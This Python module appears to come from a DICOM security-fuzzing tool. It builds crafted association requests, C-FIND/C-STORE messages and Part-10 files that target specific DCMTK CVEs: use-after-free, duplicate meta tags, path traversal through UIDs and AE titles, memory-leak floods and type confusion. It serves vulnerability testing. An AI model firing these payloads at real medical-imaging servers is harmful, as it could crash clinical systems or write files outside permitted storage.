# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

from ._dimse import _cfind_pdata_bytes, _cstore_sequence_bytes, _icsma_metadata
from ._injection import _injection_base_dataset

class _CVEAttacksDimse:

    # Implicit-VR DIMSE command elements — shared implementations live in
    # c_scare.wire; aliased here so existing call sites stay untouched.
    _dimse_ui = staticmethod(wire.dimse_ui)
    _dimse_us = staticmethod(wire.dimse_us)
    _dimse_ul = staticmethod(wire.dimse_ul)

    @classmethod
    def _c_find_rq_command(cls, sop_class_uid: str, message_id: int = 1) -> bytes:
        body = b''.join([
            cls._dimse_ui(0x0000, 0x0002, sop_class_uid),
            cls._dimse_us(0x0000, 0x0100, 0x0020),
            cls._dimse_us(0x0000, 0x0110, message_id),
            cls._dimse_us(0x0000, 0x0700, 0x0002),
            cls._dimse_us(0x0000, 0x0800, 0x0001),
        ])
        return cls._dimse_ul(0x0000, 0x0000, len(body)) + body

    @classmethod
    def _c_move_rq_command(cls, sop_class_uid: str,
                           move_destination: str = 'C_SCARE',
                           message_id: int = 1) -> bytes:
        dest = move_destination.encode('ascii', errors='replace')
        if len(dest) % 2:
            dest += b' '
        body = b''.join([
            cls._dimse_ui(0x0000, 0x0002, sop_class_uid),
            cls._dimse_us(0x0000, 0x0100, 0x0021),
            cls._dimse_us(0x0000, 0x0110, message_id),
            struct.pack('<HHI', 0x0000, 0x0600, len(dest)) + dest,
            cls._dimse_us(0x0000, 0x0700, 0x0002),
            cls._dimse_us(0x0000, 0x0800, 0x0001),
        ])
        return cls._dimse_ul(0x0000, 0x0000, len(body)) + body

    @classmethod
    def _c_store_rq_command(cls, sop_class_uid: str, sop_instance_uid: str,
                            message_id: int = 1) -> bytes:
        body = b''.join([
            cls._dimse_ui(0x0000, 0x0002, sop_class_uid),
            cls._dimse_us(0x0000, 0x0100, 0x0001),
            cls._dimse_us(0x0000, 0x0110, message_id),
            cls._dimse_us(0x0000, 0x0700, 0x0002),
            cls._dimse_us(0x0000, 0x0800, 0x0000),
            cls._dimse_ui(0x0000, 0x1000, sop_instance_uid),
        ])
        return cls._dimse_ul(0x0000, 0x0000, len(body)) + body

    @staticmethod
    def _pdu(pdu_type: int, body: bytes) -> bytes:
        return struct.pack('!BBI', pdu_type & 0xFF, 0, len(body)) + body

    @classmethod
    def _pdata(cls, ctx_id: int, command: bytes, dataset: bytes = None) -> bytes:
        body = struct.pack('!I', len(command) + 2) + bytes([ctx_id, 0x03]) + command
        if dataset is not None:
            body += struct.pack('!I', len(dataset) + 2) + bytes([ctx_id, 0x02]) + dataset
        return cls._pdu(0x04, body)

    @staticmethod
    def _ul_item(item_type: int, value: bytes, declared_length: int = None) -> bytes:
        length = len(value) if declared_length is None else declared_length
        return struct.pack('!BBH', item_type & 0xFF, 0, length & 0xFFFF) + value

    @classmethod
    def _associate_rq(cls, abstract_syntax_uid: str,
                      called_ae: str = 'TARGET', calling_ae: str = 'C_SCARE',
                      context_id: int = 1, extra_user_items: bytes = b'',
                      extra_variable_items: bytes = b'',
                      transfer_syntax_uid: str = DEFAULT_TRANSFER_SYNTAX_UID) -> bytes:
        def _ae(value: str) -> bytes:
            return value.encode('ascii', errors='replace')[:16].ljust(16, b' ')

        app_context = cls._ul_item(0x10, b'1.2.840.10008.3.1.1.1')
        pc_body = bytes([context_id & 0xFF, 0, 0, 0])
        pc_body += cls._ul_item(0x30, abstract_syntax_uid.encode('ascii'))
        pc_body += cls._ul_item(0x40, transfer_syntax_uid.encode('ascii'))
        presentation_context = cls._ul_item(0x20, pc_body)
        max_length = cls._ul_item(0x51, struct.pack('!I', 16384))
        implementation = cls._ul_item(0x52, IMPLEMENTATION_CLASS_UID.encode('ascii'))
        user_info = cls._ul_item(0x50, max_length + implementation + extra_user_items)
        body = (struct.pack('!H', 1) + b'\x00\x00' + _ae(called_ae) + _ae(calling_ae)
                + b'\x00' * 32 + app_context + presentation_context
                + extra_variable_items + user_info)
        return cls._pdu(0x01, body)

    @classmethod
    def _mwl_cfind_steps(cls, identifier: bytes, called_ae: str = 'WORKLIST',
                         message_id: int = 1,
                         transfer_syntax_uid: str = DEFAULT_TRANSFER_SYNTAX_UID) -> List[bytes]:
        mwl_find_sop = MODALITY_WORKLIST_FIND_SOP_CLASS_UID
        return [
            cls._associate_rq(mwl_find_sop, called_ae=called_ae,
                              calling_ae='C_SCARE', context_id=1,
                              transfer_syntax_uid=transfer_syntax_uid),
            cls._pdata(1, cls._c_find_rq_command(mwl_find_sop, message_id), identifier),
            raw_release_rq(),
        ]

    # -------------------------------------------------------------------------
    # CVE-2023-32135: Use-After-Free in DCM File Parsing
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2023_32135_sequence_uaf() -> List[AttackResult]:
        """
        CVE-2023-32135: Use-After-Free in DCM File Parsing

        The parser attempts to access DICOM elements after referenced
        memory has been freed. Tests sequence pointer attacks.
        """
        results = []

        # Test 1: Omit critical sequence tags
        data = struct.pack('<HH', 0x7FE0, 0x0010)  # Pixel Data tag
        data += b'SQ'
        data += b'\x00\x00'
        data += struct.pack('<I', 0xFFFFFFFF)  # Undefined length
        # No sequence items - reference will dangle
        data += struct.pack('<HH', 0xFFFE, 0xE0DD)  # Sequence delim
        data += struct.pack('<I', 0)

        results.append(AttackResult(
            name='cve_2023_32135_01_missing_sequence_items',
            category='cve',
            payload=data,
            description='Sequence with undefined length but no items',
            expected_behavior='Parser may access freed sequence memory',
            metadata={'cve': 'CVE-2023-32135',
                      'bug_class': 'dangling-sequence-reference',
                      'delivery_hint': 'cstore'}
        ))

        # Test 2: Invalid nested dataset pointers (beyond EOF)
        data = struct.pack('<HH', 0x0008, 0x1115)  # Referenced Series Sequence
        data += b'SQ'
        data += b'\x00\x00'
        data += struct.pack('<I', 0xFFFFFFFF)
        data += struct.pack('<HH', 0xFFFE, 0xE000)  # Item
        data += struct.pack('<I', 0x7FFFFFFF)  # Points way beyond EOF
        # No actual item data

        results.append(AttackResult(
            name='cve_2023_32135_02_invalid_nested_pointer',
            category='cve',
            payload=data,
            description='Sequence item with offset beyond EOF',
            expected_behavior='Parser should detect invalid offset',
            metadata={'cve': 'CVE-2023-32135',
                      'bug_class': 'oob-item-length',
                      'delivery_hint': 'cstore'}
        ))

        # Test 3: Premature sequence termination (truncated file)
        data = struct.pack('<HH', 0x0040, 0xA730)  # Content Sequence
        data += b'SQ'
        data += b'\x00\x00'
        data += struct.pack('<I', 0xFFFFFFFF)
        data += struct.pack('<HH', 0xFFFE, 0xE000)  # Item start
        data += struct.pack('<I', 0xFFFFFFFF)
        data += struct.pack('<HH', 0x0008, 0x0100)  # Some element
        # Truncate here - no delimiters

        results.append(AttackResult(
            name='cve_2023_32135_03_premature_termination',
            category='cve',
            payload=data,
            description='Sequence truncated without delimiters',
            expected_behavior='Parser may leave dangling references',
            metadata={'cve': 'CVE-2023-32135',
                      'bug_class': 'truncated-sequence',
                      'delivery_hint': 'cstore'}
        ))

        return results

    # -------------------------------------------------------------------------
    # ICSMA-26-181-01: OFFIS DCMTK Toolkit <= 3.7.0
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_50003_cget_bit_preserving_path_traversal() -> List[AttackResult]:
        """
        CVE-2026-50003: a hostile C-GET SCP can make a DCMTK client using
        bit-preserving storage write outside the selected output directory.
        """
        results = []
        payloads = [
            ('relative', '../../outside-cget/c-scare-cget.dcm'),
            ('absolute', '/tmp/c-scare-cget/escaped.dcm'),
        ]
        for payload_id, path_value in payloads:
            ds = _injection_base_dataset()
            ds[0x00080018] = Element(0x0008, 0x0018, 'UI', path_value)
            metadata = _icsma_metadata(
                'CVE-2026-50003',
                'CWE-22',
                'rogue C-GET SCP feeding a DCMTK client in bit-preserving '
                'storage mode',
                'instrumented C-GET SCU/client-response harness seeded with '
                'path-bearing C-STORE sub-operations',
                'DCMTK C-GET client',
            )
            metadata.update({
                'target_role': 'scu-client',
                'delivery': 'hostile-cget-cstore',
                'target_field': '(0008,0018) SOP Instance UID',
                'traversal_payload': path_value,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': path_value,
            })
            results.append(AttackResult(
                name=f'cve_2026_50003_cget_bit_preserving_{payload_id}',
                category='cve',
                payload=ds.encode(),
                description='C-GET C-STORE sub-operation carries a path-like '
                            f'SOP Instance UID ({payload_id})',
                expected_behavior='Client must confine bit-preserved output to '
                                  'the selected storage directory',
                metadata=metadata,
            ))
        return results

    @staticmethod
    def cve_2026_50254_storescp_association_leak() -> List[AttackResult]:
        """CVE-2026-50254: repeated crafted connection requests leak memory
        in storescp single-process mode."""
        malformed_max_length = raw_item(0x51, b'')
        payload = raw_associate_rq(
            'STORESCP',
            'C-SCARE-FZ',
            CT_IMAGE_STORAGE_SOP_CLASS_UID,
            user_info_payload=malformed_max_length,
        )
        metadata = _icsma_metadata(
            'CVE-2026-50254',
            'CWE-401',
            'repeat this single A-ASSOCIATE-RQ against a live storescp and '
            'watch RSS/availability',
            'AFLNet net-storescp with LSan triage and --include-queue leak '
            'replays',
            'storescp',
        )
        metadata.update({
            'target_role': 'scp-server',
            'delivery': 'raw-pdu',
            'repeat_for_detection': 1000,
            'expected_monitor': 'memory-growth-or-lsan',
            'bug_class': 'truncated-user-information-item',
        })
        return [AttackResult(
            name='cve_2026_50254_storescp_assoc_leak_truncated_max_length',
            category='cve',
            payload=payload,
            description='storescp association request with a malformed Maximum '
                        'Length user-information sub-item',
            expected_behavior='storescp must reject the association and release '
                              'all per-request allocations',
            metadata=metadata,
        )]

    @staticmethod
    def cve_2026_35505_association_request_leak() -> List[AttackResult]:
        """CVE-2026-35505: repeated crafted connection requests leak memory
        until a single-process service is killed."""
        duplicate_max_length = raw_item(0x51, struct.pack('!I', 0))
        duplicate_max_length += raw_item(0x51, struct.pack('!I', 0xFFFFFFFF))
        payload = raw_associate_rq(
            'DCMQRSCP',
            'C-SCARE-FZ',
            VERIFICATION_SOP_CLASS_UID,
            user_info_payload=duplicate_max_length,
        )
        metadata = _icsma_metadata(
            'CVE-2026-35505',
            'CWE-401',
            'repeat crafted A-ASSOCIATE-RQ against the affected single-process '
            'DCMTK SCP and watch RSS/availability',
            'AFLNet network SCP profile with LSan triage and queue replay for '
            'leak-only findings',
            'DCMTK single-process SCP',
        )
        metadata.update({
            'target_role': 'scp-server',
            'delivery': 'raw-pdu',
            'repeat_for_detection': 1000,
            'expected_monitor': 'memory-growth-or-lsan',
        })
        return [AttackResult(
            name='cve_2026_35505_assoc_leak_duplicate_max_length',
            category='cve',
            payload=payload,
            description='Association request carries duplicate Maximum Length '
                        'sub-items with conflicting values',
            expected_behavior='SCP must reject or normalize the association and '
                              'release all per-request allocations',
            metadata=metadata,
        )]

    @staticmethod
    def cve_2026_52868_worklist_directory_escape() -> List[AttackResult]:
        """CVE-2026-52868: worklist query escapes the intended per-AE
        worklist storage area."""
        identifier = Dataset()
        identifier = identifier / Element(0x0008, 0x0050, 'SH', '')
        identifier = identifier / Element(0x0010, 0x0010, 'PN', '')
        identifier = identifier / Element(0x0010, 0x0020, 'LO', '')
        assoc = raw_associate_rq(
            '../ORTHO',
            'C-SCARE-FZ',
            MODALITY_WORKLIST_FIND_SOP_CLASS_UID,
        )
        pdata = _cfind_pdata_bytes(identifier)
        release = raw_release_rq()
        metadata = _icsma_metadata(
            'CVE-2026-52868',
            'CWE-22',
            'C-FIND against a worklist SCP configured with multiple per-AE '
            'storage areas, using a traversal-shaped Called AE Title',
            'future AFLNet net-dcmwlm/worklist profile with per-AE directory '
            'fixtures and response-diff oracle',
            'DCMTK worklist SCP',
        )
        metadata.update({
            'target_role': 'scp-server',
            'delivery': 'dicom-cfind-sequence',
            'query_sop_class_uid': MODALITY_WORKLIST_FIND_SOP_CLASS_UID,
            'called_ae_title': '../ORTHO',
            'greybox_prerequisite': 'add an instrumented worklist SCP target '
                                    'profile; net-dcmqrscp is not a worklist '
                                    'server',
            'steps': [assoc, pdata, release],
        })
        return [AttackResult(
            name='cve_2026_52868_worklist_called_ae_traversal',
            category='cve',
            payload=assoc + pdata + release,
            description='Modality Worklist C-FIND uses a traversal-shaped '
                        'Called AE Title to probe per-AE directory isolation',
            expected_behavior='Worklist SCP must not return records outside '
                              'the Called AE Title storage area',
            metadata=metadata,
        )]

    @staticmethod
    def cve_2026_44628_worklist_type_confusion() -> List[AttackResult]:
        """CVE-2026-44628: crafted worklist query can crash the worklist
        server when normal storage/lockfile/record preconditions exist.

        Negotiates Explicit VR Little Endian so (0040,0100) Scheduled Procedure
        Step Sequence is parsed on the wire with explicit VR 'LO' rather than
        as an Implicit VR sequence.
        """
        identifier = Dataset()
        identifier = identifier / Element(0x0008, 0x0060, 'CS', 'CT')
        identifier = identifier / Element(0x0010, 0x0010, 'PN', '*')
        identifier = identifier / Element(0x0040, 0x0100, 'LO', 'not-a-sequence')
        variable_items = raw_item(0x10, b'1.2.840.10008.3.1.1.1')
        variable_items += raw_presentation_context(
            MODALITY_WORKLIST_FIND_SOP_CLASS_UID,
            transfer_syntax_uid=EXPLICIT_VR_LITTLE_ENDIAN_UID,
            context_id=1)
        variable_items += raw_user_information()
        assoc = raw_associate_rq_with_items(
            'WORKLIST', 'C-SCARE-FZ', variable_items)
        pdata = _cfind_pdata_bytes(identifier, message_id=2, implicit_vr=False)
        release = raw_release_rq()
        metadata = _icsma_metadata(
            'CVE-2026-44628',
            'CWE-843',
            'single C-FIND against a seeded worklist SCP with valid Called AE, '
            'storage directory, lockfile, and at least one matching record',
            'future AFLNet net-dcmwlm/worklist profile with seeded records and '
            'ASan/UBSan crash triage',
            'DCMTK worklist SCP',
        )
        metadata.update({
            'target_role': 'scp-server',
            'delivery': 'dicom-cfind-sequence',
            'query_sop_class_uid': MODALITY_WORKLIST_FIND_SOP_CLASS_UID,
            'default_called_ae_title': 'WORKLIST',
            'target_field': '(0040,0100) Scheduled Procedure Step Sequence',
            'type_confusion': 'SQ tag encoded as LO scalar',
            'preconditions': [
                'valid Called AE Title',
                'configured worklist storage directory',
                'expected lockfile exists',
                'at least one matching worklist record',
            ],
            'greybox_prerequisite': 'add an instrumented worklist SCP target '
                                    'profile; net-dcmqrscp is not a worklist '
                                    'server',
            'steps': [assoc, pdata, release],
        })
        return [AttackResult(
            name='cve_2026_44628_worklist_sps_sequence_type_confusion',
            category='cve',
            payload=assoc + pdata + release,
            description='Modality Worklist C-FIND encodes Scheduled Procedure '
                        'Step Sequence as a scalar LO value',
            expected_behavior='Worklist SCP must reject the mistyped key without '
                              'crashing',
            metadata=metadata,
        )]

    # -------------------------------------------------------------------------
    # CVE-2024-24793: Use-After-Free in File Meta Information
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2024_24793_duplicate_meta_tags() -> List[AttackResult]:
        """
        CVE-2024-24793: Use-After-Free in File Meta Information

        When inserting duplicate tags into File Meta Information header,
        the element is freed but still referenced.

        The duplicate is the attack, so everything around it is conformant:
        a full Type 1 File Meta group with a (0002,0000) Group Length that
        spans the duplicate, and a Data Set behind it. Emitting the preamble,
        ``DICM`` and the bare duplicate left a file with no group length and
        no Transfer Syntax UID, which ``DcmMetaInfo::read`` rejects at the
        header — the duplicate-insertion path that holds the use-after-free
        was never reached, and the run recorded a rejection that said nothing
        about the bug.
        """
        results = []

        def duplicated(tag_element: int, duplicate: Element, **meta_kw):
            """Standard meta with ``duplicate`` inserted after its original.

            Placing it immediately after the element it duplicates is what a
            parser meets in the wild, and keeps the rest of the group in the
            ascending tag order PS3.5 §7.1 requires.
            """
            meta = standard_file_meta(**meta_kw)
            at = max(i for i, e in enumerate(meta)
                     if e.tag.element == tag_element) + 1
            meta.insert(at, duplicate)
            return part10_file(meta, dataset=minimal_dataset())

        # Test 1: Duplicate Transfer Syntax UID
        results.append(AttackResult(
            name='cve_2024_24793_01_duplicate_transfer_syntax',
            category='cve',
            payload=duplicated(
                0x0010, Element(0x0002, 0x0010, 'UI', EXPLICIT_VR_LE_UID),
                transfer_syntax='1.2.840.10008.1.2'),
            description='Two Transfer Syntax UID elements in meta header',
            expected_behavior='Parser may UAF on duplicate insertion',
            metadata={'cve': 'CVE-2024-24793',
                      'payload_region': REGION_WHOLE_FILE,
                      'bug_class': 'duplicate-meta-element'}
        ))

        # Test 2: Duplicate Media Storage SOP Class
        results.append(AttackResult(
            name='cve_2024_24793_02_duplicate_sop_class',
            category='cve',
            payload=duplicated(
                0x0002, Element(0x0002, 0x0002, 'UI',
                                '1.2.840.10008.5.1.4.1.1.4'),
                sop_class_uid='1.2.840.10008.5.1.4.1.1.2'),
            description='Two Media Storage SOP Class elements',
            expected_behavior='Parser may UAF on duplicate',
            metadata={'cve': 'CVE-2024-24793',
                      'payload_region': REGION_WHOLE_FILE,
                      'bug_class': 'duplicate-meta-element'}
        ))

        # Test 3: Duplicate with different VRs. 'LO' rather than 'UI' for the
        # same tag, so a parser that keys its free on the first VR and its
        # read on the second disagrees with itself about the value's length.
        results.append(AttackResult(
            name='cve_2024_24793_03_duplicate_different_vr',
            category='cve',
            payload=duplicated(
                0x0010, Element(0x0002, 0x0010, 'LO', EXPLICIT_VR_LE_UID),
                transfer_syntax='1.2.840.10008.1.2'),
            description='Duplicate tag with conflicting VRs',
            expected_behavior='Parser confusion on VR',
            metadata={'cve': 'CVE-2024-24793',
                      'payload_region': REGION_WHOLE_FILE,
                      'bug_class': 'duplicate-meta-element-vr-conflict'}
        ))

        # Test 4: Rapid duplicate sequence (many duplicates)
        meta = standard_file_meta(transfer_syntax='1.2.840.10008.1.2')
        at = max(i for i, e in enumerate(meta) if e.tag.element == 0x0010) + 1
        for _ in range(9):
            meta.insert(at, Element(0x0002, 0x0010, 'UI', '1.2.840.10008.1.2'))
        results.append(AttackResult(
            name='cve_2024_24793_04_rapid_duplicates',
            category='cve',
            payload=part10_file(meta, dataset=minimal_dataset()),
            description='10 consecutive duplicate Transfer Syntax tags',
            expected_behavior='Multiple UAF opportunities',
            metadata={'cve': 'CVE-2024-24793',
                      'payload_region': REGION_WHOLE_FILE,
                      'bug_class': 'duplicate-meta-element'}
        ))

        # Test 5: Preamble-less C-STORE Data Set starting with duplicate Group
        # 0002 elements so is_part10() is False and dataset_from_part10() +
        # overlay.carry() keep the duplicate File Meta tags on the wire over
        # DIMSE C-STORE.
        dup_meta_body = (
            Element(0x0002, 0x0001, 'OB', b'\x00\x01').encode()
            + Element(0x0002, 0x0002, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID).encode()
            + Element(0x0002, 0x0003, 'UI', '1.2.3.4.5.24793.5').encode()
            + Element(0x0002, 0x0010, 'UI', '1.2.840.10008.1.2').encode()
            + Element(0x0002, 0x0010, 'UI', EXPLICIT_VR_LE_UID).encode()
        )
        preambleless_dup_meta = (
            Element(0x0002, 0x0000, 'UL', len(dup_meta_body)).encode()
            + dup_meta_body
            + minimal_dataset()
        )
        results.append(AttackResult(
            name='cve_2024_24793_05_preambleless_cstore_duplicate_meta',
            category='cve',
            payload=preambleless_dup_meta,
            description='Preamble-less C-STORE Data Set starting with duplicate '
                        'Group 0002 Transfer Syntax UID tags that survive DIMSE '
                        'Part-10 stripping',
            expected_behavior='Receiver must reject or safely deduplicate Group '
                              '0002 tags inside a C-STORE Data Set',
            metadata={'cve': 'CVE-2024-24793',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': EXPLICIT_VR_LE_UID,
                      'encoded_transfer_syntax': EXPLICIT_VR_LE_UID,
                      'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                      'sop_instance_uid': '1.2.3.4.5.24793.5',
                      'bug_class': 'duplicate-meta-element'}
        ))

        # Test 6: Scapy C-STORE P-DATA-TF sequence delivering the unstripped
        # Part-10 file with duplicate Group 0002 tags inside the Data PDV.
        scapy_dup_payload, scapy_dup_steps = _cstore_sequence_bytes(
            dataset=duplicated(
                0x0010, Element(0x0002, 0x0010, 'UI', EXPLICIT_VR_LE_UID),
                transfer_syntax='1.2.840.10008.1.2'),
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5.24793.6',
        )
        results.append(AttackResult(
            name='cve_2024_24793_06_scapy_cstore_pdata_duplicate_meta',
            category='cve',
            payload=scapy_dup_payload,
            description='Scapy C-STORE-RQ P-DATA-TF sequence carrying an '
                        'unstripped Part-10 duplicate-Group-0002 payload in '
                        'the Data PDV',
            expected_behavior='SCP must not UAF when parsing unstripped Part-10 '
                              'duplicate File Meta tags from a Data PDV',
            metadata={'cve': 'CVE-2024-24793',
                      'target_role': 'scp-server',
                      'delivery': 'scapy-cstore-sequence',
                      'steps': scapy_dup_steps,
                      'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                      'sop_instance_uid': '1.2.3.4.5.24793.6',
                      'bug_class': 'duplicate-meta-element'}
        ))

        return results
